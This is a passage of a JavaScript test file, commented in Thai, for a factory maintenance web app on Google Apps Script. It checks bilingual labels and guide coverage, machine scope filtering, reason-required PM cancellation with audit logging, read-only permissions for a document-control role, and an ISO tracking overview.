  // tt(ไทย, อังกฤษ) ฝั่งอังกฤษห้ามมีไทยปน ฝั่งไทยต้องเป็นไทย
  const S = "(`(?:[^`\\\\]|\\\\.)*`|\"(?:[^\"\\\\]|\\\\.)*\"|'(?:[^'\\\\]|\\\\.)*')";
  const bad = [...app.matchAll(new RegExp("\\btt\\(\\s*" + S + "\\s*,\\s*" + S + "\\s*\\)", "g"))].filter((m) => TH.test(m[2]) || !TH.test(m[1])).map((m) => m[1].slice(0, 30));
  assert.deepStrictEqual(bad, [], "tt() สลับข้างหรือมีไทยในฝั่งอังกฤษ: " + bad.join(" | "));

  // ปุ่มที่ใช้คำเดียวกับสถานะแต่แปลต่างกัน ต้องบอกคำแปลเองด้วย data-en และตัวแปลต้องอ่านมัน
  assert.strictEqual(first["ยกเลิก"], "Cancelled");
  assert.ok(/id="admUCancel"[^>]*data-en="Cancel"/.test(app) && /id="admMCancel"[^>]*data-en="Cancel"/.test(app), "ปุ่ม ยกเลิก ของฟอร์มแอดมินต้องเป็น Cancel");
  assert.ok(/getAttribute\("data-en"\)/.test(app), "ตัวแปลต้องอ่าน data-en");
}

/* ═══ คู่มือ 2 ภาษา — GUIDE_EN ต้องครบทุกหัวข้อ โครงเท่ากับต้นฉบับไทย ═══
   คู่มือวาดจากข้อมูล ไม่ผ่านตัวแปลของหน้าเว็บ หัวข้อที่ไม่มีคำแปลจะกลับไปเป็นไทยในโหมด EN เงียบ ๆ */
{
  const src = fs.readFileSync("gas/guide.html", "utf8");
  const code = src.match(/<script>([\s\S]*?)<\/script>/)[1];
  const cut = (name, end) => { const i = code.indexOf("const " + name + " ="); return code.slice(i, code.indexOf(end, i) + end.length).replace("const " + name + " =", name + " ="); };
  const ctx = {};
  vm.runInNewContext(cut("GUIDE", "\n];") + "\n" + cut("GUIDE_EN", "\n};"), ctx);
  const TH = /[฀-๿]/;
  const FIELDS = ["title", "intro", "items", "steps", "rules", "tips"];
  assert.ok(ctx.GUIDE.length >= 25);
  ctx.GUIDE.forEach((g) => {
    const e = ctx.GUIDE_EN[g.id];
    assert.ok(e, "คู่มือหัวข้อ " + g.id + " ไม่มีคำแปลอังกฤษ");
    FIELDS.forEach((f) => {
      assert.strictEqual(Boolean(e[f]), Boolean(g[f]), g.id + "." + f + ": มี/ไม่มี ไม่ตรงกับต้นฉบับไทย");
      if (!g[f]) return;
      if (Array.isArray(g[f])) assert.strictEqual(e[f].length, g[f].length, g.id + "." + f + ": จำนวนรายการไม่เท่าต้นฉบับ");
    });
    g.items.forEach((it, i) => assert.strictEqual(e.items[i].length, 2, g.id + ".items[" + i + "] ต้องเป็นคู่ [ชื่อ, คำอธิบาย]"));
    const flat = [e.title, ...(e.intro ? [e.intro] : []), ...(e.items || []).flat(), ...(e.steps || []), ...(e.rules || []), ...(e.tips || [])];
    flat.forEach((t) => {
      assert.ok(typeof t === "string" && t.trim(), g.id + ": มีข้อความอังกฤษว่าง");
      assert.ok(!t.includes("//") && !t.includes("${") && !t.includes("`") && !/<\/script/i.test(t), g.id + ": มีอักขระที่ HtmlService ตัด/ทำให้สคริปต์พัง: " + t.slice(0, 40));
    });
    // ไทยปนได้เฉพาะคำที่เป็นของจริงในระบบ (ชื่อชีต ชื่อค่าตั้งค่า ปุ่ม "ไทย") — ถ้าไทยเกินครึ่งแปลว่าแปลไม่ครบ
    flat.filter((t) => (t.match(/[฀-๿]/g) || []).length > t.length * 0.5).forEach((t) => assert.fail(g.id + ": ข้อความอังกฤษยังเป็นไทยเป็นส่วนใหญ่: " + t.slice(0, 60)));
  });
  assert.deepStrictEqual(Object.keys(ctx.GUIDE_EN).filter((k) => !ctx.GUIDE.some((g) => g.id === k)), [], "GUIDE_EN มีหัวข้อที่ GUIDE ไม่มี");
  // ตัวแสดงผลต้องเลือกตามภาษา และสลับภาษาแล้ววาดใหม่
  assert.ok(/const guideSec = \(s\) => \(LANG === "en" && GUIDE_EN\[s\.id\]/.test(src), "guideSecHtml ต้องเลือกเนื้อหาตามภาษา");
  assert.ok(/function guideSecHtml\(s0\) \{\s*const s = guideSec\(s0\);/.test(src));
  assert.ok(fs.readFileSync("gas/app.html", "utf8").includes('guideRelang === "function") guideRelang()'), "สลับภาษาแล้วต้องวาดคู่มือใหม่");
  assert.ok(!/ready: false, go: ""/.test(src) && /bound: false/.test(src), "guideBind ต้องผูกครั้งเดียว ไม่ผูกซ้ำทุกครั้งที่วาดใหม่");
}

/* ═══ แท็บขอบเขตงาน หลัก / รอง / Utility / Facility ═══
   ช่างประจำ Utility ต้องเห็นเฉพาะเครื่องของฝั่งตัวเองทั้งในสมุดเครื่อง เช็คชีต พารามิเตอร์ และแผน PM */
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8");
  const grab = (re) => app.match(re)[0];
  const src = [grab(/const SCOPE_TABS = [\s\S]*?\];\n/), grab(/function machineScopeOf\(name\) \{[\s\S]*?\n\}\n/), grab(/const scopeKeep = [^\n]*\n/)].join("\n");
  const mk = (machines, tab) => new Function("MACHINES", "scopeTab", src + "; return { machineScopeOf, scopeKeep };")(machines, tab);
  const M = [
    { name: "Extrusion 1", group: "เครื่องจักรหลัก", scope: "" },
    { name: "Arm saw", group: "เครื่องจักรรอง", scope: "" },
    { name: "Air compresser 100hp", group: "เครื่องจักรรอง", scope: "Utility" },
    { name: "Crane", group: "เครื่องจักรรอง", scope: "Facility" },
    { name: "พัดลมออฟฟิศ", group: "เครื่องใช้ไฟฟ้า", scope: "" },
  ];
  const all = mk(M, "");
  assert.deepStrictEqual(M.map((m) => all.machineScopeOf(m.name)), ["main", "sub", "utility", "facility", "other"], "ขอบเขตที่ระบุชนะประเภท · ไม่ระบุดูที่ประเภท");
  assert.strictEqual(all.machineScopeOf("  extrusion 1 "), "main", "จับชื่อแบบไม่สนตัวพิมพ์/ช่องว่าง");
  assert.strictEqual(all.machineScopeOf("เครื่องที่ไม่มีในทะเบียน"), "other");
  assert.ok(M.every((m) => all.scopeKeep(m.name)) && all.scopeKeep("ไม่มีในทะเบียน"), "แท็บ ทั้งหมด ต้องไม่ซ่อนอะไรเลย");
  const util = mk(M, "utility");
  assert.deepStrictEqual(M.filter((m) => util.scopeKeep(m.name)).map((m) => m.name), ["Air compresser 100hp"], "Utility ที่ตั้งไว้ต้องไม่โผล่ในแท็บ รอง แม้ประเภทเป็นเครื่องจักรรอง");
  assert.deepStrictEqual(M.filter((m) => mk(M, "sub").scopeKeep(m.name)).map((m) => m.name), ["Arm saw"]);

  // ทุกหน้ากรองจากตัวแปรเดียว
  assert.ok(/if \(!scopeKeep\(r\.m\.name\)\) return false;/.test(app), "สมุดเครื่องจักรต้องกรองตามแท็บ");
  assert.ok(/dailyCheck\.machines\.filter\(\(m\) => scopeKeep\(m\.name\)\)/.test(app), "เช็คชีตต้องกรองตามแท็บ");
  assert.ok(/total: inScope\.length/.test(app), "การ์ดสรุปเช็คชีตต้องนับเฉพาะเครื่องในแท็บ");
  assert.ok(/p\.machines\.filter\(\(m\) => scopeKeep\(m\.cmms \|\| m\.name\)\)/.test(app), "พารามิเตอร์ต้องกรองตามแท็บ");
  assert.ok(/scopeKeep\(x\.machine\) && \(!f \|\| x\.machine === f\)/.test(app), "แผน PM ต้องกรองตามแท็บ (pmVisible ใช้กับปฏิทิน/รายการ/ใบงาน/รายงาน)");
  // แถบ: งานเครื่องจักรสามหน้าใช้ร่วมกัน + แผน PM มีของตัวเอง · ซ่อนได้จริง · จำค่าไว้ · สลับภาษาแล้ววาดใหม่
  assert.ok(idx.includes('id="scopeBar"') && idx.includes('id="scopeBarPm"'));
  assert.ok(app.includes('$("#scopeBar").hidden = !inMach;'), "แถบขอบเขตขึ้นเฉพาะสามหน้าของงานเครื่องจักร");
  assert.ok(/\.scope-bar\[hidden\]\s*\{\s*display:\s*none/.test(css), "hidden ต้องชนะ display:flex");
  assert.ok(app.includes('localStorage.setItem("mt_scope", k)') && app.includes('localStorage.getItem("mt_scope")'));
  assert.ok(/paintScopeBars\(\);\s*if \(typeof guideRelang/.test(app), "สลับภาษาแล้วป้ายแท็บต้องวาดใหม่");
  // ฝั่งแอดมิน: เลือกขอบเขตได้ และส่งไปกับ payload
  assert.ok(app.includes('id="admMScope"') && app.includes('scope: $("#admMScope").value'));
  // จัดหมวดทีเดียวทุกเครื่อง: เก็บการเลือกไว้ก่อน กดบันทึกถึงส่ง และส่งเฉพาะเครื่องที่เปลี่ยน
  assert.ok(app.includes('id="admMScope"') && app.includes('function admScopePanel()') && app.includes('gsAuth("apiAdminSetMachineScopes", changes)'));
  assert.ok(/const scopeChanges = \(\) => ADM\.mach\.machines\.filter\(\(m\) => m\.active && scopeNow\(m\) !== \(m\.scope \|\| ""\)\)/.test(app), "ส่งเฉพาะเครื่องที่เปลี่ยน");
  assert.ok(app.includes('id === "admScopeSave") { await admScopeSave()') && app.includes('id="admScopeSave" disabled>'), "ปุ่มบันทึกต้องปิดไว้จนกว่าจะมีการเปลี่ยน");
}

/* ═══ ยกเลิกแผน PM รายครั้ง — ต้องมีเหตุผล · ยกเลิกแล้วย้อนกลับด้วยปุ่มสถานะไม่ได้ ═══
   เดิมเลือก "ยกเลิก" จากรายการสถานะได้เลยโดยไม่ต้องบอกเหตุผล ผู้จัดการถามย้อนหลังไม่ได้ว่าทำไมแผนหาย
   และ %PM Compliance ที่นับเฉพาะแผนที่ไม่ถูกยกเลิกก็ขยับได้เงียบ ๆ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const audits = [];
  Object.assign(gas, {
    Logger: { log: () => {} }, canonical_: (v) => String(v || ""), SpreadsheetApp: { flush: () => {} },
    Session: { getScriptTimeZone: () => "Asia/Bangkok" },
    Utilities: { formatDate: (d) => { const p = (n) => String(n).padStart(2, "0"); return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`; } },
    requireAuth_: () => ({ name: "ช่างชล", role: "TECH" }),
    writeAudit_: (a, t, d, who) => audits.push({ a, t, who }), clearCache: () => {},
  });
  const H = gas.PMCAL_HEAD, at = (h) => H.indexOf(h);
  const mkRow = (id, status) => { const r = H.map(() => ""); r[at("รหัส")] = id; r[at("เครื่องจักร")] = "Cut-Slot 2"; r[at("งาน PM")] = "ตรวจเช็ครายสัปดาห์"; r[at("วันที่วางแผน")] = new Date(2026, 10, 10); r[at("สถานะ")] = status; return r; };
  const rows = [mkRow("PM-1", "วางแผนไว้"), mkRow("PM-2", "เสร็จแล้ว"), mkRow("PM-3", "เลื่อน"), mkRow("PM-4", "ยกเลิก"), mkRow("PM-5", "กำลังทำ")];
  gas.pmRows_ = () => ({ rows: rows.map((r) => r.slice()), head: H, sheet: { getRange: (r, c) => ({ setValue: (v) => { rows[r - 2][c - 1] = v; } }) } });

  const cell = (id, h) => rows.find((r) => r[at("รหัส")] === id)[at(h)];
  assert.strictEqual(typeof gas.apiPmCancel, "function", "ต้องมี apiPmCancel");
  // เหตุผลว่าง/ว่างเปล่าแต่มีช่องว่าง ห้ามผ่าน และห้ามเขียนอะไร
  ["", "   ", undefined].forEach((why) => assert.throws(() => gas.apiPmCancel("tok", "PM-1", why, "ช่างชล"), /เหตุผล/));
  // ต้องกรอกชื่อผู้ยกเลิกด้วย (ชื่อที่พิมพ์ ไม่ใช่แค่บัญชีที่ล็อกอิน) — ว่าง/ยาวเกินไม่ผ่าน
  ["", "  ", undefined].forEach((nm) => assert.throws(() => gas.apiPmCancel("tok", "PM-1", "ปิดสาย", nm), /ชื่อ/));
  assert.throws(() => gas.apiPmCancel("tok", "PM-1", "ปิดสาย", "ก".repeat(61)), /ชื่อ.*60/);
  assert.strictEqual(cell("PM-1", "สถานะ"), "วางแผนไว้", "ปฏิเสธแล้วต้องไม่แตะแถว");
  // ยกเลิกได้: เก็บเหตุผลไว้ที่แถว + ลง Audit พร้อมเหตุผลและชื่อคนกด
  const r = gas.apiPmCancel("tok", "PM-1", "  ปิดสายการผลิตถาวร  ", " สมชาย ใจดี ");
  assert.strictEqual(r.ok, true);
  assert.deepStrictEqual([cell("PM-1", "สถานะ"), cell("PM-1", "เหตุผลที่เลื่อน")], ["ยกเลิก", "ปิดสายการผลิตถาวร (ยกเลิกโดย สมชาย ใจดี)"], "แถวต้องเก็บทั้งเหตุผลและชื่อคนยกเลิก");
  assert.ok(audits.length === 1 && /PM-1/.test(audits[0].t) && /ปิดสายการผลิตถาวร/.test(audits[0].t) && /สมชาย ใจดี/.test(audits[0].t) && audits[0].who === "ช่างชล", "Audit ต้องมีรหัส เหตุผล ชื่อที่กรอก และบัญชีที่กด");
  assert.ok(cell("PM-5", "สถานะ") === "กำลังทำ" && gas.apiPmCancel("tok", "PM-5", "รื้อเครื่อง", "ช่างชล").ok, "งานที่กำลังทำก็ยกเลิกได้");
  // ที่ทำเสร็จแล้ว/เลื่อนแล้ว/ยกเลิกไปแล้ว ยกเลิกซ้ำไม่ได้ — ประวัติที่ปิดแล้วห้ามถูกเขียนทับ
  [["PM-2", /เสร็จแล้ว/], ["PM-3", /เลื่อน/], ["PM-4", /ยกเลิกไปแล้ว/]].forEach(([id, re]) => assert.throws(() => gas.apiPmCancel("tok", id, "ลองดู", "ช่างชล"), re));
  assert.strictEqual(cell("PM-2", "สถานะ"), "เสร็จแล้ว");
  // เหตุผลยาวเกินถูกตัด/ปฏิเสธ — ช่องนี้ไปโผล่ในรายงานและไลน์
  assert.throws(() => gas.apiPmCancel("tok", "PM-1", "ก".repeat(201), "ช่างชล"), /ไม่เกิน 200/);
  // ทางลัดผ่านรายการสถานะต้องปิด ไม่งั้นข้ามเหตุผลได้
  assert.throws(() => gas.apiPmUpdate("tok", "PM-5", { status: "ยกเลิก" }), /ปุ่มยกเลิกแผน/);
  assert.ok(/function apiPmCancel\(token, id, reason, name\) \{\s*var user = requireAuth_\(token\)/.test(fs.readFileSync("gas/Code.gs", "utf8")), "ต้องล็อกอินก่อน (บัญชี TV ดูอย่างเดียวถูกกันที่ requireAuth_)");

  // หน้าจอ: ปุ่มยกเลิกพร้อมช่องเหตุผล · ตัวเลือก "ยกเลิก" ในรายการสถานะต้องหายไป · เปิดซ้ำที่ยกเลิกแล้วไม่ได้
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  assert.ok(idx.includes('id="pmCancelReason"') && idx.includes('id="pmCancelName"') && idx.includes('id="pmCancelBtn"'));
  assert.ok(app.includes('addEventListener("click", cancelPmItem)') && app.includes('gsAuth("apiPmCancel", pmOpenId'));
  /* รายการสถานะที่ตั้งเองได้ต้องมี ยกเลิก กลับมา แต่ "เลื่อน" กับ "รออนุมัติเลื่อน" ตั้งตรง ๆ ไม่ได้
     (ต้องผ่านปุ่มเลื่อนแผน เพื่อให้มีรายการชดเชย / คำขอที่ผู้จัดการอนุมัติ) */
  assert.ok(/\.filter\(\(x\) => x !== "เลื่อน" && x !== PM_PENDING\)/.test(app) && !/x !== "เลื่อน" && x !== "ยกเลิก"/.test(app), "ตัวเลือก ยกเลิก ต้องกลับมาในรายการสถานะ");
  // เลือก ยกเลิก ในรายการสถานะ → ช่องชื่อ+เหตุผลขึ้น · กดบันทึกสถานะต้องวิ่งทางยกเลิก (ไม่ส่ง ยกเลิก ให้ apiPmUpdate ตรง ๆ)
  assert.ok(/function syncPmCancelBox\(\)/.test(app) && app.includes('$("#pmItemStatus").addEventListener("change", syncPmCancelBox)'), "เลือกยกเลิกแล้วกล่องต้องขึ้น");
  assert.ok(/async function savePmItem\(\) \{[\s\S]*?=== "ยกเลิก"[\s\S]*?cancelPmItem\(\)/.test(app), "บันทึกสถานะ ยกเลิก ต้องเรียก cancelPmItem");
  assert.ok(app.includes('if (!$("#pmCancelName").value.trim())'), "ต้องเช็คชื่อก่อนเรียก server");
  assert.ok(app.indexOf('if (!$("#pmCancelReason").value.trim())') < app.indexOf('gsAuth("apiPmCancel", pmOpenId'), "ต้องเช็คเหตุผลก่อนเรียก server");
  assert.ok(app.includes("confirm(") && /async function cancelPmItem\(\) \{[\s\S]*?confirm\(/.test(app), "ยกเลิกแล้วย้อนไม่ได้ ต้องถามยืนยันก่อน");
}

// MT = ช่างซ่อมบำรุง ต้องมีใน RANK (ไม่งั้นได้ RANK 0 เงียบ ๆ เหมือนที่เคยเกิดกับ ADMIN) และไม่ใช่หัวหน้า
{
  assert.strictEqual(gas.RANK.MT, gas.RANK.TECH);
  assert.ok(gas.RANK.MT < gas.RANK.LEAD, "ช่างซ่อมบำรุงต้องไม่ได้สิทธิ์หัวหน้าโดยบังเอิญ");
}

/* ═══ DCC (ผู้ควบคุมเอกสาร ISO): ดูอย่างเดียว · เข้า R&D/งานวิศวกรไม่ได้ · มีหน้า "ติดตาม ISO" ═══ */
{
  const J2 = (x) => JSON.parse(JSON.stringify(x));   // ผลจาก vm เป็นคนละ realm — deepStrictEqual เทียบ prototype ไม่ผ่าน
  const g = {};
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  vm.runInNewContext(code, g);
  const pad = (n) => String(n).padStart(2, "0");
  Object.assign(g, { Logger: { log: () => {} }, dayKey_: (d) => `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())}`, canonical_: (v) => String(v || "") });

  const who = {
    dcc: { email: "dcc@x", name: "ดีซีซี", role: "MT", perms: "DCC" },
    dccEng: { email: "de@x", name: "ดีซีซีวิศวกร", role: "ENG", perms: "RD,DCC" },     // ใส่ RD ปนมาในช่องเดียวกันเอง (ชีตแก้มือได้) ก็ต้องไม่ได้ R&D
    dccLead: { email: "dl@x", name: "ดีซีซีหัวหน้า", role: "LEAD", perms: "DCC" },
    adm: { email: "a@x", name: "แอดมิน", role: "ADMIN", perms: "DCC" },
    tech: { email: "t@x", name: "ช่าง", role: "TECH", perms: "" },
    tv: { email: "tv@x", name: "ทีวี", role: "TV", perms: "" },
  };
  const live = {};
  Object.values(who).forEach((u) => (live[u.email] = { name: u.name, role: u.role, active: true, perms: u.perms }));
  g.userFromToken_ = (t) => (who[t] ? { email: who[t].email, name: who[t].name, role: who[t].role } : null);
  g.usersNow_ = () => live;

  // ── เขียนไม่ได้: ฟังก์ชันที่ไม่ประกาศ readOnlyOk ถูกปฏิเสธที่ requireAuth_ จุดเดียว ไม่ว่าบทบาทในชีตจะสูงแค่ไหน ──
  ["dcc", "dccEng", "dccLead"].forEach((t) => {
    assert.throws(() => g.requireAuth_(t), /DCC ดูข้อมูลได้อย่างเดียว/, t + ": เขียนไม่ได้");
    assert.throws(() => g.requireAuth_(t, "LEAD"), /DCC ดูข้อมูลได้อย่างเดียว/, t + ": แม้หน้าหัวหน้างานก็เขียนไม่ได้");
    assert.strictEqual(g.requireAuth_(t, undefined, true).name.length > 0, true, t + ": อ่านได้");
  });
  assert.strictEqual(g.requireAuth_("tech").role, "TECH", "ช่างทั่วไปไม่กระทบ");
  assert.strictEqual(g.requireAuth_("adm").role, "ADMIN", "ADMIN ไม่ถูกจำกัด แม้ใส่ DCC ไว้ด้วย");

  // ── R&D และงานวิศวกร: DCC เข้าไม่ได้แม้บทบาทเป็น ENG/LEAD หรือมี RD ปนมา ──
  assert.strictEqual(g.rdLevel_(g.requireAuth_("dccEng", undefined, true)), "", "RD,DCC → ไม่ได้ R&D");
  assert.strictEqual(g.rdLevel_(g.requireAuth_("adm", undefined, true)), "edit", "ADMIN ยังเข้า R&D ได้");
  assert.strictEqual(g.engLevel_(Object.assign({}, who.dccEng, { perms: "DCC" })), "", "ENG + DCC → ไม่มีงานวิศวกร");
  assert.strictEqual(g.engLevel_(Object.assign({}, who.dccLead, { perms: "DCC" })), "", "LEAD + DCC → ไม่มีงานวิศวกร");
  assert.strictEqual(g.engLevel_(Object.assign({}, who.dccLead, { perms: "" })), "manager", "LEAD ที่ไม่มี DCC ยังเป็นผู้จัดการเหมือนเดิม");
  assert.throws(() => g.requireEng_("dccEng"), /ดูข้อมูลได้อย่างเดียว/, "requireEng_ ไม่ส่ง readOnlyOk → DCC ถูกกันก่อนถึงเช็คบทบาท");
  assert.throws(() => g.apiEngBoard("dccLead"), /DCC/, "apiEngBoard ปฏิเสธ DCC");
  assert.throws(() => g.apiRdBoard("dcc"), /./, "apiRdBoard ปฏิเสธ DCC");

  // ── ใครเห็นหน้า ISO ──
  assert.deepStrictEqual(J2(g.apiIsoAccess("dcc")), { level: "view", restricted: true });
  assert.deepStrictEqual(J2(g.apiIsoAccess("adm")), { level: "view", restricted: false });
  assert.deepStrictEqual(J2(g.apiIsoAccess("tech")), { level: "", restricted: false });
  assert.deepStrictEqual(J2(g.apiIsoAccess("tv")), { level: "", restricted: false });
  assert.throws(() => g.apiIsoOverview("tech"), /DCC และผู้ดูแลระบบ/);
  assert.throws(() => g.apiIsoOverview("tv"), /DCC และผู้ดูแลระบบ/);
  assert.throws(() => g.apiIsoOverview("nobody"), /เข้าสู่ระบบ/);

  // ── ใบแจ้งซ่อม ──
  const NOW = new Date(2026, 9, 20, 12, 0, 0).getTime(), D = (n) => new Date(NOW - n * 864e5).toISOString();
  const tk = (o) => Object.assign({ ticket_id: "", machine_name: "M", status: "รอซ่อม", assignee: "", completed_at: "", created_at: D(1), due_at: "", priority: "ปกติ", verification_status: "", rejection_note: "", verified_by: "", verified_at: "", cancel_reason: "" }, o);
  const rows = [
    tk({ ticket_id: "T1", status: "รอฝ่ายผลิตตรวจสอบ", completed_at: D(2) }),
    tk({ ticket_id: "T2", status: "รอฝ่ายผลิตตรวจสอบ", completed_at: D(9) }),
    tk({ ticket_id: "T3", status: "กำลังซ่อม", verification_status: "ส่งกลับแก้ไข", rejection_note: "ยังรั่ว", verified_by: "สมชาย" }),
    tk({ ticket_id: "T4", status: "รอซ่อม", due_at: D(5), priority: "ด่วน" }),
    tk({ ticket_id: "T5", status: "รอซ่อม", due_at: new Date(NOW + 864e5).toISOString() }),
    tk({ ticket_id: "T6", status: "ซ่อมเสร็จสมบูรณ์", due_at: D(30) }),
    tk({ ticket_id: "T7", status: "ยกเลิก", cancel_reason: "แจ้งซ้ำ", created_at: D(3) }),
    tk({ ticket_id: "T8", status: "ยกเลิก", cancel_reason: "  ", created_at: D(4) }),
  ];
  const t = J2(g.isoTickets_(rows, NOW));
  assert.deepStrictEqual(t.waiting.map((x) => [x.id, x.days]), [["T2", 9], ["T1", 2]], "รอตรวจรับ: เก่าสุดขึ้นก่อน พร้อมจำนวนวัน");
  assert.deepStrictEqual([t.rejectedCount, t.rejected[0].note, t.rejected[0].by], [1, "ยังรั่ว", "สมชาย"], "ถูกส่งกลับแก้ไข");
  assert.deepStrictEqual(t.overdue.map((x) => x.id), ["T4"], "เลยกำหนด: ไม่นับที่ยังไม่ถึงกำหนด ไม่นับที่ปิดแล้ว");
  assert.deepStrictEqual([t.cancelledCount, t.cancelledNoReason, t.cancelled.find((x) => x.id === "T8").noReason, t.cancelled.find((x) => x.id === "T7").noReason], [2, 1, true, false], "ยกเลิก: ใบที่ไม่มีเหตุผลถูกชี้");
  assert.strictEqual(t.openCount, 5, "ยังไม่ปิด = ไม่นับ ซ่อมเสร็จ/ยกเลิก");
  const many = Array.from({ length: 45 }, (_, i) => tk({ ticket_id: "W" + i, status: "รอฝ่ายผลิตตรวจสอบ", completed_at: D(i) }));
  const lim = J2(g.isoTickets_(many, NOW));
  assert.deepStrictEqual([lim.waitingCount, lim.waiting.length], [45, 30], "รายการตัดที่ 30 แต่จำนวนต้องเป็นของจริง");

  // ── แผน PM ──
  const pm = (o) => Object.assign({ id: "", machine: "M", task: "ตรวจ", planned: "2026-10-10", status: "วางแผนไว้", owner: "", reason: "" }, o);
  const p = J2(g.isoPmLists_([
    pm({ id: "P1", planned: "2026-10-01" }), pm({ id: "P2", planned: "2026-10-20" }), pm({ id: "P3", planned: "2026-09-01", status: "เสร็จแล้ว" }),
    pm({ id: "P4", planned: "2026-09-05", status: "เลื่อน" }), pm({ id: "P5", planned: "2026-08-01", status: "ยกเลิก", reason: "ปิดเครื่อง (ยกเลิกโดย สมชาย)" }), pm({ id: "P6", planned: "2026-08-15", status: "ยกเลิก" }),
  ], "2026-10-20"));
  assert.deepStrictEqual(p.overdue.map((x) => x.id), ["P1"], "เลยกำหนด = ก่อนวันนี้และยังไม่เสร็จ/เลื่อน/ยกเลิก (วันนี้เองยังไม่นับ)");
  assert.deepStrictEqual([p.cancelledCount, p.cancelledNoReason, p.cancelled[0].id], [2, 1, "P6"], "ยกเลิก: ล่าสุดก่อน และนับที่ไม่มีเหตุผล");

  // ── ประกอบทั้งหน้า: ส่วนไหนอ่านไม่ได้ ต้องไม่ทำให้ทั้งหน้าล้ม ──
  const auditRows = [[new Date(2026, 9, 19), "ช่าง", "แก้ใบ", "T1", "สถานะ", "รอซ่อม", "กำลังซ่อม"], [new Date(2026, 9, 20), "แอดมิน", "ล้างงาน PM ซ้อนวัน", "", "", "", ""]];
  const head = g.PMCAL_HEAD, pmRow = (id, planned, status, reason) => { const r = head.map(() => ""); r[0] = id; r[1] = "M"; r[2] = "ตรวจ"; r[3] = new Date(planned); r[5] = status; r[9] = reason || ""; return r; };
  Object.assign(g, {
    rowsToObjects_: () => rows,
    pmRows_: () => ({ head, rows: [pmRow("P1", "2026-10-01", "วางแผนไว้"), pmRow("P5", "2026-08-01", "ยกเลิก", "ปิดเครื่อง")] }),
    toDate_: (v) => (v instanceof Date ? v : v ? new Date(v) : null),
    apiPmCalendar: () => ({ summary: { total: 4, done: 3, compliance: 75 } }),
    apiGetDailyCheck: (_t, d) => ({ date: d, total: 10, checked: d.endsWith("20") ? 10 : 6, abnormal: 1, noWho: false }),
    apiParamStatus: () => ({ asOf: "2026-10-19", round: "A", machines: [{ form: "FM-MT-10", stale: false, approved: "รับรองแล้ว" }, { form: "FM-MT-10", stale: false, approved: "" }, { form: "FM-MT-11", stale: true, approved: "" }] }),
    partsRead_: () => [{ "รหัสคู่มือ": "B1", "ชื่อคู่มือ": "คู่มือมีไฟล์", "ไฟล์ (Drive)": "https://drive.google.com/file/d/1234567890abcdefghijklmnop/view", "ใช้งาน": "ใช่" }, { "รหัสคู่มือ": "B2", "ชื่อคู่มือ": "คู่มือไม่มีไฟล์", "ไฟล์ (Drive)": "", "ใช้งาน": "ใช่" }, { "รหัสคู่มือ": "B3", "ชื่อคู่มือ": "เลิกใช้", "ไฟล์ (Drive)": "", "ใช้งาน": "ไม่" }],
    driveId_: (v) => { const m = /\/d\/([\w-]{20,})/.exec(String(v || "")); return m ? m[1] : ""; },
    iso_: (v) => (v instanceof Date ? v.toISOString() : String(v || "")),
    ss_: () => ({ getSheetByName: () => ({ getLastRow: () => 3, getRange: (r, c, n) => ({ getValues: () => auditRows.slice(r - 2, r - 2 + n) }) }) }),
    Date: (function () { const R = Date; class F extends R { constructor(...a) { a.length ? super(...a) : super(NOW); } static now() { return NOW; } } return F; })(),
  });
  const o = J2(g.apiIsoOverview("dcc"));
  assert.deepStrictEqual([o.tickets.waitingCount, o.pm.overdueCount, o.pm.cancelledNoReason, o.pm.summary.compliance], [2, 1, 0, 75]);
  assert.strictEqual(o.check.days.length, 7, "เช็คชีตย้อนหลัง 7 วัน");
  assert.deepStrictEqual([o.param.total, o.param.stale, o.param.awaitingApproval], [3, 1, 1], "พารามิเตอร์: ไม่ได้ลงรอบนี้ / ลงแล้วรอรับรอง");
  assert.deepStrictEqual(o.param.forms, [{ code: "FM-MT-10", machines: 2 }, { code: "FM-MT-11", machines: 1 }], "นับเครื่องต่อรหัสฟอร์ม");
  assert.deepStrictEqual([o.docs.manualCount, o.docs.manualNoFile], [2, ["คู่มือไม่มีไฟล์"]], "คู่มือที่ยังไม่มีไฟล์ถูกชี้ (เล่มที่เลิกใช้ไม่นับ)");
  assert.deepStrictEqual(o.audit.map((a) => a.action), ["ล้างงาน PM ซ้อนวัน", "แก้ใบ"], "Audit ใหม่ก่อนเก่า");
  g.apiParamStatus = () => { throw new Error("ยังไม่ได้ตั้ง PARAM_SHEET_ID"); };
  const o2 = J2(g.apiIsoOverview("adm"));
  assert.ok(o2.param.error && /PARAM_SHEET_ID/.test(o2.param.error) && o2.tickets.waitingCount === 2, "ส่วนเดียวพัง ส่วนอื่นยังขึ้น");

  // ── หน้าที่ DCC ต้องไม่ได้ผ่านทางอื่น: ทุก api ที่รับ token และไม่ประกาศอ่านอย่างเดียว ต้องผ่าน requireAuth_/requireEng_/requireRd_ (ซึ่งกัน DCC) ──
  const bypass = [...code.matchAll(/^function (api\w+)\(token\b[^)]*\) \{([\s\S]*?)\n\}/gm)].filter((m) => !/requireAuth_|requireEng_|requireRd_|paramBulkUser_|verify_\(token\)|ownerOnly_|userFromToken_/.test(m[2])).map((m) => m[1]);
  assert.deepStrictEqual(bypass.filter((n) => n !== "apiGetConfig" && n !== "apiLogin"), [], "api ที่รับ token แต่ไม่ผ่านตัวกันสิทธิ์: " + bypass.join(", "));
}
}

// ── DCC ฝั่งหน้าเว็บ: เมนู ISO + ซ่อมงานวิศวกร + วาดหน้า (รันฟังก์ชันจริงด้วยของปลอม) ──
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8");
  assert.ok(/id="navIso"[^>]*data-tab="iso"/.test(idx) && /id="navIso" data-tab="iso"|class="tab-btn hidden" id="navIso"/.test(idx), "เมนู ISO ซ่อมไว้ก่อน (hidden) จนกว่า server บอกว่ามีสิทธิ์");
  assert.ok(idx.includes('id="tab-iso"') && idx.includes('id="isoBody"') && idx.includes('id="isoReload"'));
